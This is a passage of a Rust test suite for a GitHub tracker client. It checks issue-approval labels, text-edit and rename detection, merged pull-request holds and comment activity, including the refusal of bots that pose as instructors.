            .approval(REPO, 6, &names(who), &project_identity(bot).bots)
            .unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    }

    #[test]
    fn a_label_applied_by_the_projects_app_bot_approves_the_issue() {
        let answer = events_reply(
            &[ready_on(LABELED, bot(APP_SLUG))],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&answer, &["tom"], Some(APP_BOT)),
            approved(LABELED, APP_BOT)
        );
        // With no App held, the bot's label is refused, as on base.
        assert_eq!(
            approval_as(&answer, &["tom"], None),
            refused(by_non_instructor(Some(APP_SLUG), LABELED))
        );
    }

    #[test]
    fn a_body_edit_by_the_projects_app_bot_after_the_label_does_not_refuse_the_issue() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, bot(APP_SLUG))),
            &[e(CREATED, "eve"), e(AFTER, bot(APP_SLUG))],
        );
        assert_eq!(
            approval_as(&answer, &["tom"], Some(APP_BOT)),
            approved(LABELED, "tom")
        );
        assert_eq!(
            approval_as(&answer, &["tom"], None),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_title_rename_by_the_projects_app_bot_after_the_label_does_not_refuse_the_issue() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, bot(APP_SLUG))],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&answer, &["tom"], Some(APP_BOT)),
            approved(LABELED, "tom")
        );
        assert_eq!(
            approval_as(&answer, &["tom"], None),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_label_edit_or_rename_by_another_app_is_refused_though_the_projects_app_is_held() {
        let label = events_reply(
            &[ready_on(LABELED, bot("other-app"))],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&label, &["tom"], Some(APP_BOT)),
            refused(by_non_instructor(Some("other-app"), LABELED))
        );
        let edit = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, bot("other-app"))),
            &[e(CREATED, "eve"), e(AFTER, bot("other-app"))],
        );
        assert_eq!(
            approval_as(&edit, &["tom"], Some(APP_BOT)),
            refused(edited_after(LABELED))
        );
        let rename = events_reply(
            &[
                ready_on(LABELED, "tom"),
                rename_event(AFTER, bot("other-app")),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&rename, &["tom"], Some(APP_BOT)),
            refused(edited_after(LABELED))
        );
    }

    #[test]
    fn a_bot_actor_named_like_an_instructor_is_refused_though_the_projects_app_is_held() {
        let label = events_reply(
            &[ready_on(LABELED, bot("tom"))],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&label, &["tom"], Some(APP_BOT)),
            refused(by_non_instructor(Some("tom"), LABELED))
        );
        let edit = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, bot("tom"))),
            &[e(CREATED, "eve"), e(AFTER, bot("tom"))],
        );
        assert_eq!(
            approval_as(&edit, &["tom"], Some(APP_BOT)),
            refused(edited_after(LABELED))
        );
        let rename = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, bot("tom"))],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            approval_as(&rename, &["tom"], Some(APP_BOT)),
            refused(edited_after(LABELED))
        );
        // A person named like the App's slug is not the App either.
        let person = events_reply(&[ready_on(LABELED, APP_SLUG)], None, &creation_only("eve"));
        assert_eq!(
            approval_as(&person, &["tom"], Some(APP_BOT)),
            refused(by_non_instructor(Some(APP_SLUG), LABELED))
        );
    }

    #[test]
    fn the_text_check_counts_an_edit_or_rename_by_the_projects_app_bot_as_the_factorys_own() {
        let answer = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, bot(APP_SLUG))],
            Some(e(AFTER, bot(APP_SLUG))),
            &[e(CREATED, "eve"), e(AFTER, bot(APP_SLUG))],
        );
        let check = |bot: Option<&str>| {
            let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
            let found = fake
                .text_check(
                    REPO,
                    6,
                    LABELED,
                    &names(&["tom"]),
                    &project_identity(bot).bots,
                )
                .unwrap();
            assert_eq!(fake.calls(), vec![approval_call()]);
            found
        };
        assert_eq!(check(Some(APP_BOT)), TextCheck::Unchanged);
        assert_eq!(check(None), TextCheck::Changed);
    }

    #[test]
    fn a_claims_removal_of_the_label_by_the_projects_app_bot_is_the_claims() {
        let answer = events_reply(
            &[
                ready_on(LABELED, "tom"),
                ready_off(AFTER, bot(APP_SLUG)),
                label_event("LabeledEvent", AFTER, bot(APP_SLUG), "factory:triage"),
            ],
            None,
            &creation_only("eve"),
        );
        let claimed = |bot: Option<&str>| {
            let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
            let found = fake
                .claimed_approval(REPO, 6, &project_identity(bot), &names(&["tom"]))
                .unwrap();
            assert_eq!(fake.calls(), vec![approval_call()]);
            found
        };
        assert_eq!(claimed(Some(APP_BOT)), approved(LABELED, "tom"));
        // Without the App, a removal by it is somebody else's, as on base.
        assert_eq!(claimed(None), refused(Refusal::LabelNotFound));
        // Another App's removal is not the claim's.
        assert_eq!(
            claimed(Some("other-app[bot]")),
            refused(Refusal::LabelNotFound)
        );
    }

    #[test]
    fn approval_for_a_repo_that_is_not_owner_name_makes_no_call() {
        let fake = FakeTracker::new();
        let error = fake
            .approval("softfac", 6, &names(&["tom"]), &[])
            .unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output")),
            "{error}"
        );
        assert!(fake.calls().is_empty());
    }

    // ---- text_check ----

    fn text_check_of(answer: &str, since: &str, who: &[&str]) -> TextCheck {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake.text_check(REPO, 6, since, &names(who), &[]).unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    }

    #[test]
    fn text_check_tells_unchanged_from_changed_from_unjudged() {
        // Unchanged: instructors only.
        let instructors = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, "tom")],
            Some(e(AFTER, "tom")),
            &[e(CREATED, "eve"), e(AFTER, "tom")],
        );
        assert_eq!(
            text_check_of(&instructors, LABELED, &["tom"]),
            TextCheck::Unchanged
        );
        // Changed: a stranger's rename, a deleted account's edit.
        let renamed = events_reply(
            &[ready_on(LABELED, "tom"), rename_event(AFTER, "eve")],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            text_check_of(&renamed, LABELED, &["tom"]),
            TextCheck::Changed
        );
        let edited = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(AFTER, NOBODY)),
            &[e(CREATED, "eve"), e(AFTER, NOBODY)],
        );
        assert_eq!(
            text_check_of(&edited, LABELED, &["tom"]),
            TextCheck::Changed
        );
    }

    #[test]
    fn text_check_says_unjudged_when_the_histories_cannot_be_read_whole() {
        // A full page of body edits after the label, all by instructors, with more behind it.
        let times = seconds_after_label(100);
        let oldest_first: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
        let last = Some(e(&times[99], "tom"));
        let full = events_reply(&[ready_on(LABELED, "tom")], last, &oldest_first);
        assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
        // A stranger shown on that page is still a change: it wins.
        let mut with_stranger = oldest_first.clone();
        with_stranger[50] = e(&times[50], "eve");
        let stranger = events_reply(&[ready_on(LABELED, "tom")], last, &with_stranger);
        assert_eq!(
            text_check_of(&stranger, LABELED, &["tom"]),
            TextCheck::Changed
        );
    }

    #[test]
    fn text_check_ignores_who_applied_labels_but_not_bots() {
        // Labels are not text: a stranger's label event is not a change.
        let labelled = events_reply(
            &[
                ready_on(LABELED, "tom"),
                label_event("LabeledEvent", AFTER, "eve", "bug"),
            ],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            text_check_of(&labelled, LABELED, &["tom"]),
            TextCheck::Unchanged
        );
        // A bot with an instructor's login is not an instructor.
        let rename = rename_event(AFTER, bot("tom"));
        let by_bot = events_reply(
            &[ready_on(LABELED, "tom"), rename],
            None,
            &creation_only("eve"),
        );
        assert_eq!(
            text_check_of(&by_bot, LABELED, &["tom"]),
            TextCheck::Changed
        );
    }

    #[test]
    fn text_check_cannot_judge_histories_that_may_hide_something() {
        // A full page of body edits all at or after the moment.
        let times = seconds_after_label(100);
        let history: Vec<Edit> = times.iter().map(|t| e(t, "tom")).collect();
        let edits = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e(&times[99], "tom")),
            &history,
        );
        assert_eq!(
            text_check_of(&edits, LABELED, &["tom"]),
            TextCheck::Unjudged
        );

        // A full timeline page whose oldest event is at or after the moment may hide renames.
        let events: Vec<Value> = (0..100).map(|_| rename_event(AFTER, "tom")).collect();
        let full = approval_reply(&events, 150, None, &creation_only("eve"));
        assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
        // The same page with its oldest event before the moment shows everything after it.
        let mut reaching = vec![rename_event("2026-10-04T09:00:00Z", "eve")];
        reaching.extend(events.into_iter().skip(1));
        let reaching_answer = approval_reply(&reaching, 150, None, &creation_only("eve"));
        assert_eq!(
            text_check_of(&reaching_answer, LABELED, &["tom"]),
            TextCheck::Unchanged
        );

        // The newest body entry must be the last edit.
        let stale = approval_reply_raw(
            &[ready_on(LABELED, "tom")],
            1,
            Some(e(AFTER, "tom")),
            &[e(CREATED, "eve")],
            1,
        );
        assert_eq!(
            text_check_of(&stale, LABELED, &["tom"]),
            TextCheck::Unjudged
        );
    }

    #[test]
    fn a_cut_off_timeline_page_whose_oldest_event_is_exactly_at_since_cannot_be_judged() {
        // Events before `since` could still be hidden at the same second, so the page must
        // reach strictly before it.
        let page = |oldest: &str| {
            let mut events = vec![rename_event(oldest, "tom")];
            events.extend((0..99).map(|_| rename_event(AFTER, "tom")));
            approval_reply(&events, 150, None, &creation_only("eve"))
        };
        assert_eq!(
            text_check_of(&page(LABELED), LABELED, &["tom"]),
            TextCheck::Unjudged
        );
        assert_eq!(
            text_check_of(&page(AFTER), LABELED, &["tom"]),
            TextCheck::Unjudged
        );
        assert_eq!(
            text_check_of(&page("2026-10-04T09:59:59Z"), LABELED, &["tom"]),
            TextCheck::Unchanged
        );
    }

    #[test]
    fn each_half_of_the_timeline_cut_off_rule_alone_stops_the_judgement() {
        let renames =
            |n: usize| -> Vec<Value> { (0..n).map(|_| rename_event(AFTER, "tom")).collect() };
        // A full page of 100 with nothing more: still a page that may have been cut.
        let full = approval_reply(&renames(100), 100, None, &creation_only("eve"));
        assert_eq!(text_check_of(&full, LABELED, &["tom"]), TextCheck::Unjudged);
        // Fewer than 100 shown with a larger total: something is hidden.
        let short = approval_reply(&renames(99), 120, None, &creation_only("eve"));
        assert_eq!(
            text_check_of(&short, LABELED, &["tom"]),
            TextCheck::Unjudged
        );
        // The control: 99 shown of a total of 99 is the whole timeline.
        let whole = approval_reply(&renames(99), 99, None, &creation_only("eve"));
        assert_eq!(
            text_check_of(&whole, LABELED, &["tom"]),
            TextCheck::Unchanged
        );
    }

    #[test]
    fn text_check_is_changed_for_a_stranger_edit_or_rename_at_or_after_the_moment() {
        let edited = |at: &str, who: Who<'static>| {
            events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(at, who)),
                &[e(CREATED, "eve"), e(at, who)],
            )
        };
        let renamed = |at: &str, who: Who<'static>| {
            events_reply(
                &[ready_on(LABELED, "tom"), rename_event(at, who)],
                None,
                &creation_only("eve"),
            )
        };
        for at in [LABELED, AFTER] {
            for who in [Who::User("eve"), NOBODY] {
                assert_eq!(
                    text_check_of(&edited(at, who), LABELED, &["tom"]),
                    TextCheck::Changed
                );
                assert_eq!(
                    text_check_of(&renamed(at, who), LABELED, &["tom"]),
                    TextCheck::Changed
                );
            }
        }
        // One second before the moment is before it.
        assert_eq!(
            text_check_of(
                &edited("2026-10-04T09:59:59Z", Who::User("eve")),
                LABELED,
                &["tom"]
            ),
            TextCheck::Unchanged
        );
        assert_eq!(
            text_check_of(
                &renamed("2026-10-04T09:59:59Z", Who::User("eve")),
                LABELED,
                &["tom"]
            ),
            TextCheck::Unchanged
        );
    }

    #[test]
    fn text_check_with_a_timestamp_that_is_not_githubs_form_makes_no_call() {
        for since in ["", "2026-10-04 10:00:00Z", "2026-10-04T10:00:00", "now"] {
            let fake = FakeTracker::new();
            let error = fake
                .text_check(REPO, 6, since, &names(&["tom"]), &[])
                .unwrap_err();
            assert!(
                is_parse_error_of(Some(error), &args(&["api", "graphql"])),
                "{since}"
            );
            assert!(fake.calls().is_empty(), "{since}");
        }
    }

    #[test]
    fn text_check_errors_are_typed() {
        let bad = FakeTracker::answering([Answer::ok("not json")]);
        let parse = bad
            .text_check(REPO, 6, LABELED, &names(&["tom"]), &[])
            .unwrap_err();
        assert!(is_parse_error_of(Some(parse), &approval_call()));

        let failed = FakeTracker::answering([Answer::fail(1, "HTTP 502")]);
        let error = failed
            .text_check(REPO, 6, LABELED, &names(&["tom"]), &[])
            .unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::NoAnswer, message: m } if m.contains("exited with status 1")),
            "{error}"
        );

        let answer = events_reply(
            &[ready_on(LABELED, "tom")],
            Some(e("later", "tom")),
            &creation_only("tom"),
        );
        let malformed = FakeTracker::answering([Answer::ok(answer)]);
        let error = malformed
            .text_check(REPO, 6, LABELED, &names(&["tom"]), &[])
            .unwrap_err();
        assert!(is_parse_error_of(Some(error), &approval_call()));
    }

    // ---- text_edited_since ----

    fn edited_since_of(answer: &str, since: &str) -> bool {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake.text_edited_since(REPO, 6, since).unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    }

    #[test]
    fn text_edited_since_is_false_when_nothing_touched_the_text_at_or_after_the_moment() {
        // An edit and a rename before the moment, by anyone, and a label event after it.
        let answer = events_reply(
            &[
                rename_event("2026-10-04T09:00:00Z", "eve"),
                ready_on(LABELED, "tom"),
                label_event("LabeledEvent", AFTER, "eve", "bug"),
            ],
            Some(e("2026-10-04T09:59:59Z", "tom")),
            &[e(CREATED, "eve"), e("2026-10-04T09:59:59Z", "tom")],
        );
        assert!(!edited_since_of(&answer, LABELED));
    }

    #[test]
    fn text_edited_since_is_true_for_any_edit_or_rename_at_or_after_the_moment_even_an_instructors()
    {
        for at in [LABELED, AFTER] {
            let edited = events_reply(
                &[ready_on(LABELED, "tom")],
                Some(e(at, "tom")),
                &[e(CREATED, "eve"), e(at, "tom")],
            );
            assert!(edited_since_of(&edited, LABELED), "edit at {at}");
            let renamed = events_reply(
                &[ready_on(LABELED, "tom"), rename_event(at, "tom")],
                None,
                &creation_only("eve"),
            );
            assert!(edited_since_of(&renamed, LABELED), "rename at {at}");
        }
    }

    #[test]
    fn text_edited_since_is_true_when_the_timeline_may_hide_a_rename() {
        // A full page of newer label events with more behind it: a rename at the moment could
        // be among the hidden ones.
        let events: Vec<Value> = (0..100)
            .map(|i| {
                label_event(
                    "LabeledEvent",
                    &format!("2026-10-04T11:{}:{}Z", pad(i / 60), pad(i % 60)),
                    "eve",
                    "bug",
                )
            })
            .collect();
        let answer = approval_reply(&events, 150, None, &creation_only("eve"));
        assert!(edited_since_of(&answer, LABELED));
    }

    #[test]
    fn text_edited_since_refuses_a_moment_that_is_not_a_github_timestamp() {
        let fake = FakeTracker::new();
        let error = fake.text_edited_since(REPO, 6, "yesterday").unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output"))
        );
        assert!(fake.calls().is_empty());
    }

    mod merged_hold_of_an_issue {
        use super::*;

        const MERGED: &str = LABELED;

        fn asked() -> (BTreeSet<u64>, BTreeSet<String>) {
            (
                BTreeSet::from([12]),
                BTreeSet::from(["fac/6-1".to_string()]),
            )
        }

        fn reply(pull: Value, on_branch: Value, edits: Value) -> Value {
            let newest = edits["nodes"][0].clone();
            json!({"data": {"repository": {
                "issue": {
                    "lastEditedAt": newest["editedAt"],
                    "editor": newest["editor"],
                    "userContentEdits": edits,
                },
                "p12": pull,
                "b0": on_branch,
            }}})
        }

        fn pull(state: &str, merged_at: Option<&str>) -> Value {
            json!({"number": 12, "state": state, "mergedAt": merged_at})
        }

        fn on_branch(pulls: &[(u64, &str, bool)], total: usize) -> Value {
            let nodes: Vec<Value> = pulls
                .iter()
                .map(|(number, at, fork)| {
                    json!({"number": number, "mergedAt": at, "isCrossRepository": fork})
                })
                .collect();
            json!({"totalCount": total, "nodes": nodes})
        }

        fn created() -> Value {
            edits_json(&newest_first(&[e(CREATED, "tom")]), 1)
        }

        fn read(answer: Value) -> (Result<MergedHold, TrackerError>, Vec<Vec<String>>) {
            let fake = FakeTracker::answering([Answer::ok(answer.to_string())]);
            let (prs, branches) = asked();
            let found = fake.merged_hold(REPO, 6, &prs, &branches, &names(&["Tom"]));
            (found, fake.calls())
        }

        fn found(answer: Value) -> MergedHold {
            read(answer).0.unwrap()
        }

        fn held(number: u64, at: &str) -> MergedHold {
            MergedHold::Held(MergedPull {
                number,
                merged_at: at.into(),
            })
        }

        #[test]
        fn asks_for_every_pull_request_branch_and_edit_in_one_call() {
            let (answer, calls) = read(reply(
                pull("MERGED", Some(MERGED)),
                on_branch(&[], 0),
                created(),
            ));
            assert_eq!(answer.unwrap(), held(12, MERGED));
            assert_eq!(calls.len(), 1);
            let call = calls[0].join(" ");
            for part in [
                "p12: pullRequest(number: 12) { number state mergedAt }",
                "b0: pullRequests(headRefName: $b0, states: [MERGED], first: 100)",
                "$b0: String!",
                "b0=fac/6-1",
                "issue(number: $number)",
                "userContentEdits(first: 100)",
            ] {
                assert!(call.contains(part), "{part} is not in {call}");
            }
        }

        #[test]
        fn reads_nothing_for_an_issue_whose_runs_name_no_work() {
            let fake = FakeTracker::new();
            assert_eq!(
                fake.merged_hold(
                    REPO,
                    6,
                    &BTreeSet::new(),
                    &BTreeSet::new(),
                    &names(&["tom"])
                )
                .unwrap(),
                MergedHold::Clear
            );
            assert!(fake.calls().is_empty());
        }

        #[test]
        fn is_clear_while_no_pull_request_of_a_run_has_merged() {
            for state in ["OPEN", "CLOSED"] {
                assert_eq!(
                    found(reply(pull(state, None), on_branch(&[], 0), created())),
                    MergedHold::Clear
                );
            }
        }

        #[test]
        fn counts_a_merged_pull_request_on_a_branch_but_not_one_from_a_fork() {
            assert_eq!(
                found(reply(
                    pull("CLOSED", None),
                    on_branch(&[(14, AFTER, false), (15, LATER, true)], 2),
                    created(),
                )),
                held(14, AFTER)
            );
        }

        #[test]
        fn is_lifted_only_by_an_instructors_edit_after_the_newest_merge() {
            let after_two_merges = |edits: &[Edit]| {
                found(reply(
                    pull("MERGED", Some(MERGED)),
                    on_branch(&[(12, MERGED, false), (14, AFTER, false)], 2),
                    edits_json(&newest_first(edits), edits.len()),
                ))
            };
            for (at, by, lifted) in [
                (LATER, "tom", true),
                (LATER, "eve", false),
                (AFTER, "tom", false),
                (LABELED, "tom", false),
                (BEFORE, "tom", false),
            ] {
                let expected = if lifted {
                    MergedHold::Clear
                } else {
                    held(14, AFTER)
                };
                assert_eq!(
                    after_two_merges(&[e(CREATED, "eve"), e(at, by)]),
                    expected,
                    "{by} at {at}"
                );
            }
        }

        #[test]
        fn an_app_that_carries_an_instructors_login_lifts_nothing() {
            assert_eq!(
                found(reply(
                    pull("MERGED", Some(MERGED)),
                    on_branch(&[], 0),
                    edits_json(
                        &newest_first(&[e(CREATED, "tom"), e(AFTER, Who::Bot("tom"))]),
                        2
                    ),
                )),
                held(12, MERGED)
            );
        }

        #[test]
        fn a_list_of_edits_cut_off_before_the_merge_is_not_judged() {
            let cut = |oldest: &str| {
                found(reply(
                    pull("MERGED", Some(MERGED)),
                    on_branch(&[], 0),
                    edits_json(&newest_first(&[e(oldest, "eve"), e(LATER, "eve")]), 150),
                ))
            };
            assert_eq!(
                cut(AFTER),
                MergedHold::EditsCut(MergedPull {
                    number: 12,
                    merged_at: MERGED.into()
                })
            );
            assert_eq!(cut(BEFORE), held(12, MERGED));
        }

        #[test]
        fn an_answer_that_leaves_something_out_is_an_error() {
            let whole = reply(pull("MERGED", Some(MERGED)), on_branch(&[], 0), created());
            let without = |path: &str| {
                let mut answer = whole.clone();
                answer["data"]["repository"]
                    .as_object_mut()
                    .unwrap()
                    .remove(path);
                answer
            };
            for (what, answer) in [
                ("the pull request", without("p12")),
                ("the branch", without("b0")),
                ("the issue", without("issue")),
                (
                    "the merge time",
                    reply(pull("MERGED", None), on_branch(&[], 0), created()),
                ),
                (
                    "a known state",
                    reply(pull("QUEUED", None), on_branch(&[], 0), created()),
                ),
                (
                    "a merge time in UTC",
                    reply(
                        pull("MERGED", Some("yesterday")),
                        on_branch(&[], 0),
                        created(),
                    ),
                ),
                (
                    "every pull request on the branch",
                    reply(
                        pull("CLOSED", None),
                        on_branch(&[(14, AFTER, false)], 101),
                        created(),
                    ),
                ),
                (
                    "an edit time in UTC",
                    reply(
                        pull("CLOSED", None),
                        on_branch(&[], 0),
                        edits_json(&newest_first(&[e("yesterday", "tom")]), 1),
                    ),
                ),
            ] {
                let (found, calls) = read(answer);
                assert!(is_parse_error_of(found.err(), &calls[0]), "without {what}");
            }
        }
    }

    #[test]
    fn approval_sends_one_graphql_call_for_the_issue_and_uses_the_instructors_it_is_given() {
        let answer = json!({"data": {"repository": {"issue": {
            "timelineItems": {
                "totalCount": 1,
                "nodes": [ready_on("2026-10-04T11:36:21Z", "rawphp")],
            },
            "lastEditedAt": null,
            "editor": null,
            "userContentEdits": edits_json(&[e("2026-10-04T09:50:06Z", "outsider")], 1),
        }}}})
        .to_string();
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake.approval(REPO, 10, &names(&["rawphp"]), &[]).unwrap();
        assert_eq!(found, approved("2026-10-04T11:36:21Z", "rawphp"));
        let calls = fake.calls();
        assert_eq!(calls.len(), 1);
        assert_eq!(calls[0][..2], args(&["api", "graphql"])[..]);
        assert!(calls[0].contains(&"number=10".to_string()));
    }

    /// A recorded answer of the approval query: the label at 10:00 and an outsider's rename at
    /// 10:30.
    const RENAMED_BY_OUTSIDER: &str = r#"{"data":{"repository":{"issue":{"timelineItems":{"totalCount":2,"nodes":[{"__typename":"LabeledEvent","createdAt":"2026-10-04T10:00:00Z","actor":{"__typename":"User","login":"rawphp"},"label":{"name":"factory:ready"}},{"__typename":"RenamedTitleEvent","createdAt":"2026-10-04T10:30:00Z","actor":{"__typename":"User","login":"outsider"}}]},"lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"outsider"}}]}}}}}"#;

    #[test]
    fn text_check_sends_one_graphql_call_per_check_and_uses_the_instructors_it_is_given() {
        let fake = FakeTracker::answering([
            Answer::ok(RENAMED_BY_OUTSIDER),
            Answer::ok(RENAMED_BY_OUTSIDER),
            Answer::ok(RENAMED_BY_OUTSIDER),
        ]);
        // The rename is at or after the first moment and before the second.
        assert_eq!(
            fake.text_check(REPO, 10, "2026-10-04T10:00:00Z", &names(&["rawphp"]), &[])
                .unwrap(),
            TextCheck::Changed
        );
        assert_eq!(
            fake.text_check(REPO, 10, "2026-10-04T10:30:01Z", &names(&["rawphp"]), &[])
                .unwrap(),
            TextCheck::Unchanged
        );
        // The list passed is the one used: with the outsider as an instructor it is unchanged.
        assert_eq!(
            fake.text_check(REPO, 10, "2026-10-04T10:00:00Z", &names(&["outsider"]), &[])
                .unwrap(),
            TextCheck::Unchanged
        );
        let calls = fake.calls();
        assert_eq!(calls.len(), 3);
        for call in calls {
            assert_eq!(call.len(), 10);
            assert_eq!(call[..3], args(&["api", "graphql", "-f"])[..]);
            assert!(call[3].starts_with("query=query($owner: String!, $name: String!"));
            assert!(call[3].contains("RENAMED_TITLE_EVENT"));
            assert_eq!(
                call[4..],
                args(&[
                    "-f",
                    "owner=rawphp",
                    "-f",
                    "name=softfac",
                    "-F",
                    "number=10"
                ])[..]
            );
        }
    }

    // ---- activity_since ----

    const MARKER: &str = "<!-- softfac -->";
    const STATUS_MARKER: &str = "<!-- softfac:status -->";

    fn drop_of(id: &str, reason: DropReason) -> Dropped {
        Dropped {
            id: id.into(),
            reason,
        }
    }

    const ACT_SINCE: &str = "2026-10-04T10:00:00Z";
    const WRITTEN: &str = "2026-10-04T10:01:00Z";
    const EDIT_AT: &str = "2026-10-04T10:20:00Z";

    fn comments_call() -> Vec<String> {
        args(&[
            "api",
            &format!("repos/rawphp/softfac/issues/6/comments?since={ACT_SINCE}&per_page=100"),
            "--paginate",
        ])
    }

    fn body_edit_call() -> Vec<String> {
        args(&[
            "api",
            "graphql",
            "-f",
            &format!("query={ACTIVITY_QUERY}"),
            "-f",
            "owner=rawphp",
            "-f",
            "name=softfac",
            "-F",
            "number=6",
        ])
    }

    fn editor_call(node_ids: &[String]) -> Vec<String> {
        let mut call = args(&[
            "api",
            "graphql",
            "-f",
            &format!("query={COMMENT_EDITOR_QUERY}"),
        ]);
        for id in node_ids {
            call.push("-f".into());
            call.push(format!("ids[]={id}"));
        }
        call
    }

    fn ids(list: &[&str]) -> Vec<String> {
        list.iter().map(|id| id.to_string()).collect()
    }

    /// A REST comment as `gh api repos/R/issues/N/comments` prints it.
    fn rest_node(id: u64, author: Option<&str>, at: &str, body: &str) -> Value {
        json!({
            "id": id,
            "user": author.map(|login| json!({"login": login})),
            "node_id": format!("IC_{id}"),
            "created_at": at,
            "updated_at": at,
            "body": body,
        })
    }

    /// A comment that was edited after it was written.
    fn edited_rest_node(id: u64, author: &str, created: &str, updated: &str, body: &str) -> Value {
        let mut node = rest_node(id, Some(author), created, body);
        node["updated_at"] = json!(updated);
        node
    }

    fn rest_reply(nodes: &[Value]) -> String {
        serde_json::to_string(nodes).unwrap()
    }

    /// The issue's GraphQL answer with exactly these history nodes (newest first) and this
    /// total.
    fn body_reply_raw(body: &str, last: Option<Edit>, nodes: &[Edit], total: usize) -> String {
        json!({"data": {"repository": {"issue": {
            "body": body,
            "lastEditedAt": last.map(|(at, _)| at),
            "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
            "userContentEdits": edits_json(nodes, total),
        }}}})
        .to_string()
    }

    /// The issue's answer: the creation is the oldest entry of its history, the edit the newest.
    fn activity_body_reply(body: &str, edited: Option<Edit>) -> String {
        let mut history = vec![e(CREATED, "tom")];
        history.extend(edited);
        body_reply_raw(body, edited, &newest_first(&history), history.len())
    }

    /// A comment's editor lookup, history given newest first.
    fn editor_reply_raw(last: Option<Edit>, nodes: &[Edit], total: usize, id: &str) -> String {
        json!({"data": {"nodes": [{
            "id": id,
            "lastEditedAt": last.map(|(at, _)| at),
            "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
            "userContentEdits": edits_json(nodes, total),
        }]}})
        .to_string()
    }

    /// One lookup answer holding the nodes of several single-comment answers.
    fn editors_reply(answers: &[String]) -> String {
        let nodes: Vec<Value> = answers
            .iter()
            .flat_map(|answer| {
                let json: Value = serde_json::from_str(answer).unwrap();
                json["data"]["nodes"].as_array().unwrap().clone()
            })
            .collect();
        json!({"data": {"nodes": nodes}}).to_string()
    }

    /// The lookup of a comment written by `tom` and last edited as `last`.
    fn editor_reply_for(last: Option<Edit>, id: &str) -> String {
        let mut history = vec![e(CREATED, "tom")];
        history.extend(last);
        editor_reply_raw(last, &newest_first(&history), history.len(), id)
    }

    fn editor_reply(last: Option<Edit>) -> String {
        editor_reply_for(last, "IC_7")
    }

    fn editor_reply_history(last: Option<Edit>, oldest_first: &[Edit]) -> String {
        editor_reply_raw(
            last,
            &newest_first(oldest_first),
            oldest_first.len(),
            "IC_7",
        )
    }

    fn activity_of(fake: &FakeTracker, who: &[&str]) -> Activity {
        fake.activity_since(REPO, 6, ACT_SINCE, &names(who))
            .unwrap()
    }

    fn activity_error(fake: &FakeTracker, who: &[&str]) -> TrackerError {
        fake.activity_since(REPO, 6, ACT_SINCE, &names(who))
            .unwrap_err()
    }

    fn ids_of(activity: &Activity) -> Vec<&str> {
        activity.comments.iter().map(|c| c.id.as_str()).collect()
    }

    fn answering(answers: &[String]) -> FakeTracker {
        FakeTracker::answering(answers.iter().map(|answer| Answer::ok(answer.as_str())))
    }

    /// Whether an edited comment by `tom` survives, given the answer to the editor lookup.
    fn kept_after(answer: &str) -> bool {
        let fake = answering(&[
            rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
            answer.to_string(),
            activity_body_reply("b", None),
        ]);
        // `amy` is an instructor too, so a history that names her is not refused for that.
        !activity_of(&fake, &["tom", "amy"]).comments.is_empty()
    }

    /// What an edited comment by `tom` leaves out, with the reason, given the answer to the
    /// editor lookup.
    fn dropped_after(answer: &str) -> Vec<Dropped> {
        let fake = answering(&[
            rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
            answer.to_string(),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom", "amy"]);
        assert_eq!(
            activity.comments,
            vec![],
            "a dropped comment is not forwardable"
        );
        activity.dropped
    }

    #[test]
    fn activity_reads_the_real_shapes_and_makes_both_calls() {
        let real_rest = r#"[{"id":5978910929,"user":{"login":"rawphp","id":1},"created_at":"2026-10-04T10:13:16Z","updated_at":"2026-10-04T10:13:16Z","body":"please use serde"}]"#;
        let real_graphql = r#"{"data":{"repository":{"issue":{"body":"Outcome text","lastEditedAt":null,"editor":null,"userContentEdits":{"totalCount":1,"nodes":[{"editedAt":"2026-10-04T09:50:06Z","editor":{"__typename":"User","login":"rawphp"}}]}}}}}"#;
        let fake = answering(&[real_rest.into(), real_graphql.into()]);
        assert_eq!(
            activity_of(&fake, &["rawphp"]),
            Activity {
                comments: vec![Comment {
                    id: "5978910929".into(),
                    author: "rawphp".into(),
